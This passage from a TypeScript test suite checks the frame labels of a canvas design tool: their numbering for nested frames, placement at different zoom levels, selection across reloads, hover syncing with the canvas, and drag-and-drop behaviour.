  // Board px. The harness's view is scale 1 at (100, 80), so each frame but `narrow` is over 56 screen px. `summary` sits
  // 10 px under its parent's top, so its label would overlap the parent's and is not drawn.
  const FRAMES = [
    { id: "plans", title: "Plans", prototype: PLAY, x: 0, y: 100, width: 200, height: 120 },
    { id: "summary", title: "Summary", parent: 0, x: 10, y: 110, width: 100, height: 50 },
    { id: "dup", x: 250, y: 100, width: 200, height: 120 },
    { id: "dup", x: 0, y: 300, width: 200, height: 120 },
    { id: CUT, cut: true, x: 250, y: 300, width: 200, height: 120 },
    { id: "", x: 0, y: 500, width: 200, height: 120 },
    { id: "narrow", x: 250, y: 500, width: 40, height: 40 },
  ];
  // The harness's 150 px iframe, so its selection and hover messages still match.
  const labelled = (h: H, over: Record<string, unknown> = {}) => h.layout({ document: "d1", frames: FRAMES, ...over });
  const harness = () => { const h = selectionHarness(); labelled(h); return h; };
  const layer = (h: H) => h.marks.find(mark => mark.className === "frame-labels");
  const hits = (h: H) => layer(h)?.children ?? [];
  const hit = (h: H, at: number) => hits(h)[at]!;
  const label = (h: H, at: number) => hit(h, at).children[0]!;
  const part = (h: H, at: number, name: string) => label(h, at).children.find(child => child.className === name)?.textContent ?? "";
  // The number (with its space) and the name, as the label reads.
  const text = (h: H, at: number) => part(h, at, "frame-label-num") + part(h, at, "frame-label-text");
  const classes = (h: H, at: number) => label(h, at).className.split(" ");
  const shown = (h: H) => hits(h).flatMap((item, at) => item.hidden ? [] : [at]);
  const fire = (target: FakeMark, type: string, init: Record<string, unknown> = {}) => {
    const event = Object.assign(new Event(type, { cancelable: true }), { button: 0, clientX: 0, clientY: 0, metaKey: false, shiftKey: false, altKey: false, ctrlKey: false, ...init });
    target.dispatchEvent!(event);
    return event;
  };
  const click = (h: H, at: number, init: Record<string, unknown> = {}) => fire(hit(h, at), "click", init);
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const picks = (h: H) => posted(h).filter(message => message.type === "pick-frame");
  // A label asks the canvas for its frame's visible box (hover-frame); the canvas answers on the hover channel.
  const asked = (h: H) => posted(h).filter(message => message.type === "hover-frame").at(-1)!;
  const answer = (h: H, rect: Record<string, number> | null, over: Record<string, unknown> = {}) => {
    const question = asked(h);
    h.receive({ type: "hover", seq: question.seq, rect, frame: { index: question.index, id: question.id }, ...over });
  };
  const hoverSeq = (h: H) => Math.max(0, ...posted(h).filter(message => String(message.type).startsWith("hover")).map(message => message.seq as number));
  const frameTarget = (id: string, frameIndex: number, rect: Record<string, number>) => ({ target: { rect, tag: "section", frame: { id }, frameIndex, path: [] } });

  it("names each frame as the frame drawer does, a nested one included, with Play only on a playable one", () => {
    const h = harness();
    try {
      expect(hits(h)).toHaveLength(FRAMES.length);
      expect(FRAMES.map((_frame, at) => text(h, at))).toEqual(["1. Plans", "1.1. Summary", "2. dup", "3. dup", `4. ${CUT}`, "5. (no id)", "6. narrow"]);
      expect(FRAMES.map((_frame, at) => label(h, at).children.some(child => child.getAttribute?.("class") === "frame-label-play"))).toEqual([true, false, false, false, false, false, false]);
      expect(classes(h, 0)).toContain("playable");
      expect(classes(h, 2)).not.toContain("playable");
    } finally { h.controller.dispose(); }
  });

  // As the exported viewer's label: an ellipsis cuts only the name, so the number and Play always show.
  it("puts Play, the number and the name in parts of their own", () => {
    const h = harness();
    try {
      const parts = (at: number) => label(h, at).children.map(child => child.getAttribute?.("class") || child.className);
      expect(parts(0)).toEqual(["frame-label-play", "frame-label-num", "frame-label-text"]);
      expect([part(h, 0, "frame-label-num"), part(h, 0, "frame-label-text")]).toEqual(["1. ", "Plans"]);
      expect(parts(1)).toEqual(["frame-label-num", "frame-label-text"]);
      expect([part(h, 5, "frame-label-num"), part(h, 5, "frame-label-text")]).toEqual(["5. ", "(no id)"]);
    } finally { h.controller.dispose(); }
  });

  it("sits just above the frame's top-left corner in screen px, as wide as the frame at most, hidden under 56 px", () => {
    const h = harness();
    try {
      const { x, y, scale } = h.controller.currentView();
      expect(hit(h, 0).style).toMatchObject({ left: `${x}px`, top: `${y + 100 * scale - 22}px`, maxWidth: `${200 * scale}px` });
      expect(shown(h)).toEqual([0, 2, 3, 4, 5]);
      h.controller.zoomTo(2);
      expect(shown(h)).toEqual([0, 2, 3, 4, 5, 6]);
      const view = h.controller.currentView();
      expect(hit(h, 6).style).toMatchObject({ left: `${view.x + 250 * view.scale}px`, top: `${view.y + 500 * view.scale - 22}px`, maxWidth: `${40 * view.scale}px` });
    } finally { h.controller.dispose(); }
  });

  it("is pointer only: the layer is hidden from screen readers and no label is in the Tab order", () => {
    const h = harness();
    try {
      expect(layer(h)?.getAttribute?.("aria-hidden")).toBe("true");
      for (const item of hits(h)) {
        expect(item.getAttribute?.("tabindex") ?? null).toBeNull();
        expect((item as unknown as { tabIndex?: number }).tabIndex).toBeUndefined();
      }
    } finally { h.controller.dispose(); }
  });

  it("draws over the selection, hover and jump marks: they go in before the label layer", () => {
    const h = harness();
    try {
      h.select(1);
      expect(layer(h)?.before).toHaveBeenCalledWith(h.markOf("hover"), h.markOf("selected"));
      h.controller.jump(0);
      labelled(h);
      expect(layer(h)?.before).toHaveBeenCalledWith(h.markOf("jump-highlight"));
    } finally { h.controller.dispose(); }
  });

  it("moves with a pan and a zoom without making an element or a React render, over 1,000 top-level frames", () => {
    const h = selectionHarness();
    try {
      const frames = Array.from({ length: 1000 }, (_, i) => ({ id: `f${i}`, x: (i % 10) * 300, y: Math.floor(i / 10) * 300, width: 200, height: 120 }));
      h.layout({ frames });
      expect(hits(h)).toHaveLength(1000);
      const made = h.marks.length;
      // A publish that changes only the view goes to the header's store, not to an App render (routeCanvasPublish).
      let last = h.state();
      const viewOnly = () => { for (const call of h.changed.mock.calls) { expect(viewOnlyChange(last, call[0])).toBe(true); last = call[0]; } h.changed.mockClear(); };
      h.changed.mockClear();
      // A pan moves the layer as one: no label's own place is written.
      const placed = hits(h).map(item => ({ left: item.style.left, top: item.style.top }));
      const writes: string[] = [];
      for (const item of hits(h)) item.style = new Proxy(item.style, { set: (target, key, next: string) => { writes.push(String(key)); target[key as string] = next; return true; } });
      h.controller.wheel({ dx: 30, dy: 40, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 200 });
      expect(writes).toEqual([]);
      expect(hits(h).map(item => ({ left: item.style.left, top: item.style.top }))).toEqual(placed);
      expect(layer(h)?.style.transform).toBe("translate(-30px, -40px)");
      viewOnly();
      h.controller.zoomTo(0.5);
      viewOnly();
      const view = h.controller.currentView();
      expect(hit(h, 11).style).toMatchObject({ left: `${view.x + 300 * view.scale}px`, top: `${view.y + 300 * view.scale - 22}px`, maxWidth: "100px" });
      expect(layer(h)?.style.transform ?? "").toBe("");
      expect(h.marks.length).toBe(made);
    } finally { h.controller.dispose(); }
  });

  it("selects its own frame by index and id without moving the view: the second of a shared id and a cut id too", () => {
    const h = harness();
    try {
      const view = h.controller.currentView();
      h.current().contentWindow.postMessage.mockClear();
      click(h, 3);
      expect(picks(h)).toEqual([{ type: "pick-frame", index: 3, id: "dup", seq: 1 }]);
      click(h, 4);
      expect(picks(h).at(-1)).toEqual({ type: "pick-frame", index: 4, id: CUT, seq: 2 });
      expect(posted(h).some(message => message.type === "measure")).toBe(false);
      expect(h.controller.currentView()).toEqual(view);
      h.select(2, { target: { ...h.target, rect: { x: 250, y: 300, width: 200, height: 120 }, element: undefined, frame: { id: CUT }, frameIndex: 4 } });
      expect(h.state().selection).toMatchObject({ frameIndex: 4, frame: { id: CUT } });
      expect(classes(h, 4)).toContain("selected");
      expect(classes(h, 3)).not.toContain("selected");
    } finally { h.controller.dispose(); }
  });

  it("waits during a reload and selects its frame from the new layout; one gone from it changes nothing and says nothing", () => {
    const h = harness();
    try {
      h.controller.command("reload");
      click(h, 3);
      expect(picks(h)).toEqual([]);
      labelled(h);
      expect(picks(h)).toEqual([expect.objectContaining({ index: 3, id: "dup" })]);
      h.controller.command("reload");
      click(h, 0);
      labelled(h, { frames: [FRAMES[2]] });
      expect(picks(h)).toEqual([]);
      expect(h.state().selection).toBeNull();
      expect(h.state().notice).toBe("");
    } finally { h.controller.dispose(); }
  });

  it("keeps the selection when a reload drops the frame a waiting press named, though another frame shares its id", () => {
    const h = harness();
    try {
      h.select(1, frameTarget("plans", 0, { x: 0, y: 100, width: 200, height: 120 }));
      h.controller.command("reload");
      click(h, 3);
      // The second "dup" (index 3) is gone; the first is still there.
      labelled(h, { frames: FRAMES.filter((_frame, index) => index !== 3) });
      expect(picks(h)).toEqual([]);
      expect(h.state().selection).toMatchObject({ frame: { id: "plans" } });
      expect(h.state().notice).toBe("");
    } finally { h.controller.dispose(); }
  });

  // frame-hierarchy: nested frames get labels of their own, numbered as the drawer numbers them.
  describe("on nested frames", () => {
    // Each nested frame leaves room above it, as the guide asks: 60 and 40 board px.
    const NESTED = [
      { id: "group", title: "Survey", x: 0, y: 100, width: 600, height: 400 },
      { id: "screen", title: "Reply", parent: 0, x: 20, y: 160, width: 200, height: 120 },
      { id: "inner", title: "Form", parent: 1, x: 30, y: 200, width: 150, height: 60 },
      { id: "other", title: "Layout", x: 700, y: 100, width: 200, height: 120 },
    ];
    const nestedHarness = () => { const h = selectionHarness(); labelled(h, { frames: NESTED }); return h; };
    const texts = (h: H) => hits(h).map((_item, at) => text(h, at));

    it("labels every frame with its hierarchical number and hides nested ones below the zoom whose 32 px hold no label", () => {
      const h = nestedHarness();
      try {
        expect(texts(h)).toEqual(["1. Survey", "1.1. Reply", "1.1.1. Form", "2. Layout"]);
        expect(shown(h)).toEqual([0, 1, 2, 3]);
        h.controller.zoomTo(0.6);
        expect(shown(h)).toEqual([0, 3]);
        h.controller.zoomTo(1);
        expect(shown(h)).toEqual([0, 1, 2, 3]);
      } finally { h.controller.dispose(); }
    });

    it("selects a nested label's own frame by index and id, at once and after a reload", () => {
      const h = nestedHarness();
      try {
        click(h, 2);
        expect(picks(h).at(-1)).toMatchObject({ index: 2, id: "inner" });
        h.controller.command("reload");
        click(h, 1);
        expect(picks(h)).toEqual([]);
        labelled(h, { frames: NESTED });
        expect(picks(h).at(-1)).toMatchObject({ index: 1, id: "screen" });
      } finally { h.controller.dispose(); }
    });

    it("lights the label of the frame the canvas outlines on hover, not its parent's", () => {
      const h = nestedHarness();
      try {
        h.receive({ type: "hover", seq: hoverSeq(h), rect: { x: 30, y: 200, width: 150, height: 60 }, frame: { index: 2, id: "inner" } });
        expect([0, 1, 2, 3].map(at => classes(h, at).includes("hover"))).toEqual([false, false, true, false]);
      } finally { h.controller.dispose(); }
    });

    it("keeps each label's element when a reload changes the nesting, rewriting its number and name", () => {
      const h = nestedHarness();
      try {
        const before = [...hits(h)];
        h.controller.command("reload");
        const { parent: _parent, ...screen } = NESTED[1]!;
        labelled(h, { frames: [NESTED[0], screen, { ...NESTED[2], parent: 1 }, { ...NESTED[3], title: "Guide", parent: 0, y: 300 }] });
        expect(hits(h)).toEqual(before);
        expect(texts(h)).toEqual(["1. Survey", "2. Reply", "2.1. Form", "1.1. Guide"]);
      } finally { h.controller.dispose(); }
    });
  });

  describe("the Picker during a reload", () => {
    const begin = () => {
      const h = harness();
      const picked = vi.fn();
      h.controller.onPicked(picked);
      h.controller.pick();
      h.controller.command("reload");
      click(h, 0);
      return { h, picked };
    };

    it("waits for the new layout and takes the chip from it, with its new title", () => {
      const { h, picked } = begin();
      try {
        expect(picked).not.toHaveBeenCalled();
        expect(h.state().picking).toBe(true);
        labelled(h, { frames: [{ ...FRAMES[0], title: "Pricing" }, ...FRAMES.slice(1)] });
        expect(picked).toHaveBeenCalledWith({ kind: "picked", anchor: { frame: { id: "plans", title: "Pricing" } }, frames: expect.any(Array) });
      } finally { h.controller.dispose(); }
    });

    it("drops the press when the new layout no longer has the frame", () => {
      const { h, picked } = begin();
      try {
        labelled(h, { frames: [FRAMES[2], FRAMES[3]] });
        expect(picked).not.toHaveBeenCalled();
        expect(h.state().picking).toBe(true);
      } finally { h.controller.dispose(); }
    });

    it("drops the press when the pick ended or started again meanwhile", () => {
      const { h, picked } = begin();
      try {
        h.controller.cancelPick();
        picked.mockClear();
        h.controller.pick();
        labelled(h);
        expect(picked).not.toHaveBeenCalled();
        expect(h.state().picking).toBe(true);
      } finally { h.controller.dispose(); }
    });
  });

  describe("a press held across a reload", () => {
    const zero = (frames: Record<string, unknown>[]) => frames.map(frame => ({ ...frame, x: 0, y: 0, width: 0, height: 0 }));
    // The file changed: main's list moves on and the canvas reloads by itself, with no transition of the person's.
    const autoReload = (h: H, rev: number) => h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: rev, canvases: [h.row, h.other] }]);

    it("is dropped when the reload's first layout comes from another listed canvas, whose unmeasured layout shows no old label", () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        h.controller.command("reload");
        click(h, 0);
        labelled(h, { href: h.other.url, document: "d2", frames: zero(FRAMES) });
        expect(shown(h)).toEqual([]);
        // No report proves a link while the outgoing iframe stays; main's report after the swap does.
        expect(h.state().open?.canvas).toBe(h.row.path);
        vi.advanceTimersByTime(RELOAD_SWAP_MS);
        h.reportFrames([h.other.url]);
        expect(h.state().open?.canvas).toBe(h.other.path);
        labelled(h, { href: h.other.url, document: "d2" });
        expect(picks(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("in the Picker is dropped too when another canvas answers the reload", () => {
      const h = harness();
      try {
        const picked = vi.fn();
        h.controller.onPicked(picked);
        h.controller.pick();
        h.controller.command("reload");
        click(h, 0);
        labelled(h, { href: h.other.url, document: "d2" });
        expect(picked).not.toHaveBeenCalledWith(expect.objectContaining({ kind: "picked" }));
      } finally { h.controller.dispose(); }
    });

    it("waits out an unmeasured layout that replaced ids: the kept labels show, but act only on what the measured layout still has", () => {
      const h = harness();
      try {
        const picked = vi.fn();
        h.controller.onPicked(picked);
        h.controller.pick();
        h.controller.command("reload");
        const replaced = [{ ...FRAMES[0], id: "fresh" }, ...FRAMES.slice(1)];
        labelled(h, { frames: zero(replaced) });
        expect(shown(h)).toEqual([0, 2, 3, 4, 5]);
        expect(fire(hit(h, 0), "dragstart", { dataTransfer: { setData: vi.fn(), setDragImage: vi.fn(), types: [] } }).defaultPrevented).toBe(true);
        click(h, 0);
        expect(picked).not.toHaveBeenCalled();
        labelled(h, { frames: replaced });
        expect(picked).not.toHaveBeenCalled();
        expect(h.state().picking).toBe(true);
      } finally { h.controller.dispose(); }
    });

    it("in Select acts once measured on a frame the layout still has at that place", () => {
      const h = harness();
      try {
        h.controller.command("reload");
        labelled(h, { frames: zero(FRAMES) });
        click(h, 3);
        expect(picks(h)).toEqual([]);
        labelled(h);
        expect(picks(h)).toEqual([expect.objectContaining({ index: 3, id: "dup" })]);
      } finally { h.controller.dispose(); }
    });

    it("is dropped when its reload fails, so the next automatic reload does not take it", () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        autoReload(h, 1);
        click(h, 0);
        vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
        expect(h.state().status).toBe("failed");
        autoReload(h, 2);
        labelled(h);
        expect(picks(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it.each([
      ["the Picker", (h: H) => { h.controller.pick(); h.controller.cancelPick(); }],
      ["Capture area", (h: H) => { h.controller.startCapture(); h.controller.cancelCapture(); }],
    ])("in Select is dropped once %s was entered meanwhile, even when it ended before the layout", (_name, enter) => {
      const h = harness();
      try {
        h.controller.command("reload");
        click(h, 0);
        enter(h);
        labelled(h);
        expect(picks(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("in Select is dropped once the Picker started meanwhile", () => {
      const h = harness();
      try {
        autoReload(h, 1);
        click(h, 0);
        h.controller.pick();
        labelled(h);
        expect(picks(h)).toEqual([]);
        expect(h.state().picking).toBe(true);
      } finally { h.controller.dispose(); }
    });

    it("is dropped when the frames sharing its id changed in number, so the other one does not take it", () => {
      const h = harness();
      try {
        h.controller.command("reload");
        // The first "dup" (index 2) goes; the second moves to its place.
        click(h, 2);
        labelled(h, { frames: FRAMES.filter((_frame, index) => index !== 2) });
        expect(picks(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });
  });

  it("drops the old canvas's labels when a link adopts another listed canvas whose first layout is not measured", () => {
    const h = harness();
    try {
      labelled(h, { href: h.other.url, document: "d2", frames: FRAMES.map(frame => ({ ...frame, x: 0, y: 0, width: 0, height: 0 })) });
      expect(h.state().open?.canvas).toBe(h.other.path);
      expect(shown(h)).toEqual([]);
      expect(fire(hit(h, 0), "dragstart", { dataTransfer: { setData: vi.fn(), setDragImage: vi.fn(), types: [] } }).defaultPrevented).toBe(true);
      expect(canvasDragging()).toBe(false);
      h.current().contentWindow.postMessage.mockClear();
      click(h, 0);
      expect(picks(h)).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("puts keyboard focus on the canvas area in Select; in the Picker focus stays and the frame chip goes in", () => {
    const h = harness();
    try {
      click(h, 0);
      expect(h.viewport.focus).toHaveBeenCalledWith({ preventScroll: true, focusVisible: false });
      h.viewport.focus.mockClear();
      const picked = vi.fn();
      h.controller.onPicked(picked);
      h.controller.pick();
      expect(fire(hit(h, 0), "mousedown").defaultPrevented).toBe(true);
      // A frame without an id makes no chip, so the pick goes on.
      click(h, 5);
      expect(picked).not.toHaveBeenCalled();
      expect(h.state().picking).toBe(true);
      click(h, 0);
      expect(picked).toHaveBeenCalledWith({ kind: "picked", anchor: { frame: { id: "plans", title: "Plans" } }, frames: expect.any(Array) });
      expect(h.state().picking).toBe(false);
      expect(h.viewport.focus).not.toHaveBeenCalled();
      expect(picks(h)).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("presses with ⌘ or Shift as a plain press; Option, the right button and Ctrl select nothing", () => {
    const h = harness();
    try {
      h.current().contentWindow.postMessage.mockClear();
      click(h, 0, { metaKey: true });
      click(h, 0, { shiftKey: true });
      expect(picks(h)).toHaveLength(2);
      click(h, 0, { altKey: true });
      click(h, 0, { button: 2 });
      click(h, 0, { ctrlKey: true });
      fire(hit(h, 0), "auxclick", { button: 2 });
      expect(picks(h)).toHaveLength(2);
    } finally { h.controller.dispose(); }
  });

  it("takes one Esc to deselect the frame it selected", () => {
    const h = harness();
    try {
      click(h, 0);
      const seq = picks(h).at(-1)!.seq as number;
      h.select(seq, { target: { ...h.target, rect: { x: 0, y: 100, width: 200, height: 120 }, element: undefined, frame: { id: "plans", title: "Plans" }, frameIndex: 0 } });
      expect(h.state().selection).not.toBeNull();
      h.key("Escape");
      stepAnswer(h);
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("measures from the selection to the frame while Option rests on its label", () => {
    const h = harness();
    try {
      h.select(1);
      h.host.dispatchEvent(Object.assign(new Event("keydown"), { key: "Alt" }));
      fire(hit(h, 2), "pointerenter");
      // The frame's right part is clipped: the measurement goes to what shows.
      answer(h, { x: 250, y: 100, width: 150, height: 120 });
      expect(h.marks.find(mark => mark.className.split(" ").includes("measure"))?.hidden).toBe(false);
      expect(h.markOf("hover")).toMatchObject({ className: "mark hover measuring", style: { width: "150px" } });
    } finally { h.controller.dispose(); }
  });

  it("clears the canvas text range and closes the preset lists, as a canvas press does", () => {
    const h = harness();
    try {
      const listener = vi.fn();
      h.controller.canvasPress(listener);
      h.current().contentWindow.postMessage.mockClear();
      click(h, 0);
      expect(listener).toHaveBeenCalledOnce();
      expect(posted(h)).toContainEqual(expect.objectContaining({ type: "clear-text" }));
    } finally { h.controller.dispose(); }
  });

  describe("hover", () => {
    const hoverMark = (h: H) => h.markOf("hover")!;
    const canvasHover = (h: H, rect: Record<string, number> | null, over: Record<string, unknown> = {}) => h.receive({ type: "hover", seq: hoverSeq(h), rect, ...over });

    // Chromium sends the app no pointerleave when the pointer goes from a label straight into the out-of-process canvas.
    it("ends when the canvas hovers another target and main's cursor reading is over the canvas", async () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        (h.doc as Record<string, unknown>).elementFromPoint = () => h.current();
        canvasHover(h, { x: 0, y: 100, width: 200, height: 120 }, { frame: { index: 0, id: "plans" } });
        await vi.waitFor(() => expect(classes(h, 2)).not.toContain("hover"));
        expect(classes(h, 0)).toContain("hover");
        expect(hoverMark(h).style.top).toBe(`${h.controller.currentView().y + 100}px`);
        expect(hoverMark(h).style.left).toBe(`${h.controller.currentView().x}px`);
      } finally { h.controller.dispose(); }
    });

    // Coming back from the canvas onto the same label, Chromium sends it moves but no new pointerenter.
    it("comes back on a move over the label after the canvas took the hover, without a new pointerenter", async () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        (h.doc as Record<string, unknown>).elementFromPoint = () => h.current();
        canvasHover(h, { x: 0, y: 100, width: 200, height: 120 }, { frame: { index: 0, id: "plans" } });
        await vi.waitFor(() => expect(classes(h, 2)).not.toContain("hover"));
        const asks = posted(h).filter(message => message.type === "hover-frame").length;
        fire(hit(h, 2), "pointermove");
        expect(posted(h).filter(message => message.type === "hover-frame")).toHaveLength(asks + 1);
        expect(asked(h)).toMatchObject({ index: 2, id: "dup" });
        expect(classes(h, 2)).toContain("hover");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        expect(hoverMark(h).style.left).toBe(`${h.controller.currentView().x + 250}px`);
        // Further moves over the same label ask nothing more.
        fire(hit(h, 2), "pointermove");
        expect(posted(h).filter(message => message.type === "hover-frame")).toHaveLength(asks + 1);
      } finally { h.controller.dispose(); }
    });

    it("stays while the cursor is still on the label, whatever late canvas hover comes", async () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        (h.doc as Record<string, unknown>).elementFromPoint = () => hit(h, 2);
        canvasHover(h, { x: 0, y: 100, width: 200, height: 120 }, { frame: { index: 0, id: "plans" } });
        await new Promise(resolve => setTimeout(resolve, 0));
        expect(classes(h, 2)).toContain("hover");
        expect(classes(h, 0)).not.toContain("hover");
        expect(hoverMark(h).style.left).toBe(`${h.controller.currentView().x + 250}px`);
      } finally { h.controller.dispose(); }
    });

    it("asks the canvas for the frame's visible box and draws its hover mark there; a late canvas hover does not replace it", () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        expect(asked(h)).toMatchObject({ type: "hover-frame", index: 2, id: "dup" });
        expect(classes(h, 2)).toContain("hover");
        // A clipping ancestor hides the frame's right part (POSTMORTEM 2026-11-19).
        answer(h, { x: 250, y: 100, width: 150, height: 120 });
        const { x, y } = h.controller.currentView();
        expect(hoverMark(h)).toMatchObject({ hidden: false, style: { left: `${x + 250}px`, top: `${y + 100}px`, width: "150px", height: "120px" } });
        canvasHover(h, { x: 0, y: 300, width: 10, height: 10 });
        expect(hoverMark(h).style.left).toBe(`${x + 250}px`);
        // An answer for another frame is not this label's.
        answer(h, { x: 0, y: 300, width: 200, height: 120 }, { frame: { index: 3, id: "dup" } });
        expect(hoverMark(h).style.top).toBe(`${y + 100}px`);
      } finally { h.controller.dispose(); }
    });

    it("keeps the label's hover through the app's own pointer moves over it", () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        h.host.dispatchEvent(Object.assign(new Event("pointermove"), { altKey: false, metaKey: false }));
        expect(hoverMark(h).hidden).toBe(false);
      } finally { h.controller.dispose(); }
    });

    it("gives the canvas its hover back once the pointer leaves the label", () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        fire(hit(h, 2), "pointerleave");
        expect(posted(h).at(-1)).toMatchObject({ type: "hover-leave" });
        expect(hoverMark(h).hidden).toBe(true);
        expect(classes(h, 2)).not.toContain("hover");
        canvasHover(h, { x: 0, y: 300, width: 10, height: 10 });
        expect(hoverMark(h)).toMatchObject({ hidden: false, style: { top: `${h.controller.currentView().y + 300}px` } });
      } finally { h.controller.dispose(); }
    });

    it("draws no hover mark for a frame already selected", () => {
      const h = harness();
      try {
        h.select(1, frameTarget("plans", 0, { x: 0, y: 100, width: 200, height: 120 }));
        fire(hit(h, 0), "pointerenter");
        answer(h, null);
        expect(hoverMark(h).hidden).toBe(true);
      } finally { h.controller.dispose(); }
    });

    it("lights the label only for a hover the canvas names as that frame, whatever its box", () => {
      const h = harness();
      try {
        // A nested frame or element filling the frame has its rect but is not the frame.
        canvasHover(h, { x: 250, y: 100, width: 200, height: 120 });
        expect(classes(h, 2)).not.toContain("hover");
        // The frame itself, clipped.
        canvasHover(h, { x: 250, y: 100, width: 120, height: 120 }, { frame: { index: 2, id: "dup" } });
        expect(classes(h, 2)).toContain("hover");
        canvasHover(h, { x: 250, y: 100, width: 120, height: 120 }, { frame: { index: 2, id: "other" } });
        expect(classes(h, 2)).not.toContain("hover");
      } finally { h.controller.dispose(); }
    });

    it("lets go of the label once its frame's index names another frame", () => {
      const h = harness();
      try {
        canvasHover(h, { x: 250, y: 100, width: 200, height: 120 }, { frame: { index: 2, id: "dup" } });
        expect(classes(h, 2)).toContain("hover");
        labelled(h, { frames: [FRAMES[0], FRAMES[1], { ...FRAMES[2], id: "moved" }, ...FRAMES.slice(3)] });
        expect(classes(h, 2)).not.toContain("hover");
      } finally { h.controller.dispose(); }
    });

    it("ends with a reload and when its frame leaves the layout", () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        h.controller.command("reload");
        expect(hoverMark(h).hidden).toBe(true);
        expect(classes(h, 2)).not.toContain("hover");
        labelled(h);
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        labelled(h, { frames: [FRAMES[0]] });
        expect(hoverMark(h).hidden).toBe(true);
      } finally { h.controller.dispose(); }
    });
  });

  describe("drag", () => {
    function transfer() {
      const data = new Map<string, string>();
      return { get types() { return [...data.keys()]; }, setData: vi.fn((type: string, value: string) => { data.set(type, value); }), setDragImage: vi.fn(), effectAllowed: "", values: data };
    }

    it("carries the frame's chip once the native drag starts, with only Doan's marker on the transfer, leaving the selection and the board", () => {
      const h = harness();
      try {
        const transform = h.board.style.transform;
        h.current().contentWindow.postMessage.mockClear();
        fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
        const data = transfer();
        const start = fire(hit(h, 0), "dragstart", { clientX: 10, clientY: 10, dataTransfer: data });
        expect(start.defaultPrevented).toBe(false);
        expect(canvasDragging()).toBe(true);
        expect(canvasDragOf({ types: data.types })).toEqual({ root: "/repo", path: h.row.path, frame: { frame: { id: "plans", title: "Plans" } } });
        expect(data.types).toEqual([CANVAS_DRAG_TYPE]);
        for (const secret of ["/repo", h.row.path, "plans", "Plans"]) expect(JSON.stringify([...data.values])).not.toContain(secret);
        expect(picks(h)).toEqual([]);
        expect(h.board.style.transform).toBe(transform);
        expect(h.state().selection).toBeNull();
      } finally { h.controller.dispose(); }
    });

    it("presses on a release that no native drag took, however far it moved; a drag takes no press", () => {
      const h = harness();
      try {
        fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
        click(h, 0, { clientX: 13, clientY: 13 });
        fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
        click(h, 0, { clientX: 30, clientY: 10 });
        expect(picks(h)).toHaveLength(2);
        fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
        fire(hit(h, 0), "dragstart", { clientX: 10, clientY: 10, dataTransfer: transfer() });
        click(h, 0, { clientX: 30, clientY: 10 });
        expect(picks(h)).toHaveLength(2);
      } finally { h.controller.dispose(); }
    });

    describe("ends without touching an existing selection", () => {
      const selected = () => {
        const h = harness();
        h.select(1);
        h.current().contentWindow.postMessage.mockClear();
        return h;
      };
      const unchanged = (h: H, view: unknown) => {
        expect(h.state().selection).toMatchObject({ element: { doanId: "cta" } });
        expect(posted(h).filter(message => message.type === "clear" || message.type === "select-parent" || message.type === "pick-frame")).toEqual([]);
        expect(h.controller.currentView()).toEqual(view);
      };

      it("on a release over the empty board margin", () => {
        const h = selected();
        try {
          const view = h.controller.currentView();
          fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
          h.viewport.dispatchEvent(Object.assign(new Event("click", { bubbles: true }), { button: 0, ctrlKey: false, altKey: false }));
          unchanged(h, view);
          // The next press on the margin is its own and clears as before.
          h.host.dispatchEvent(new Event("pointerdown"));
          h.viewport.dispatchEvent(Object.assign(new Event("click", { bubbles: true }), { button: 0, ctrlKey: false, altKey: false }));
          expect(posted(h)).toContainEqual(expect.objectContaining({ type: "clear" }));
        } finally { h.controller.dispose(); }
      });

      it("on a release outside the board, and the board shield goes", () => {
        const h = selected();
        try {
          const view = h.controller.currentView();
          fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
          fire(hit(h, 0), "dragstart", { clientX: 10, clientY: 10, dataTransfer: transfer() });
          h.host.dispatchEvent(new Event("dragend"));
          fire(hit(h, 0), "dragend");
          expect(canvasDragging()).toBe(false);
          unchanged(h, view);
        } finally { h.controller.dispose(); }
      });

      it("on Esc during the drag", () => {
        const h = selected();
        try {
          const view = h.controller.currentView();
          fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
          fire(hit(h, 0), "dragstart", { clientX: 10, clientY: 10, dataTransfer: transfer() });
          const esc = Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape" });
          h.host.dispatchEvent(esc);
          expect(esc.defaultPrevented).toBe(true);
          fire(hit(h, 0), "dragend");
          expect(canvasDragging()).toBe(false);
          unchanged(h, view);
          // After the drag, Esc steps the selection back again.
          h.key("Escape");
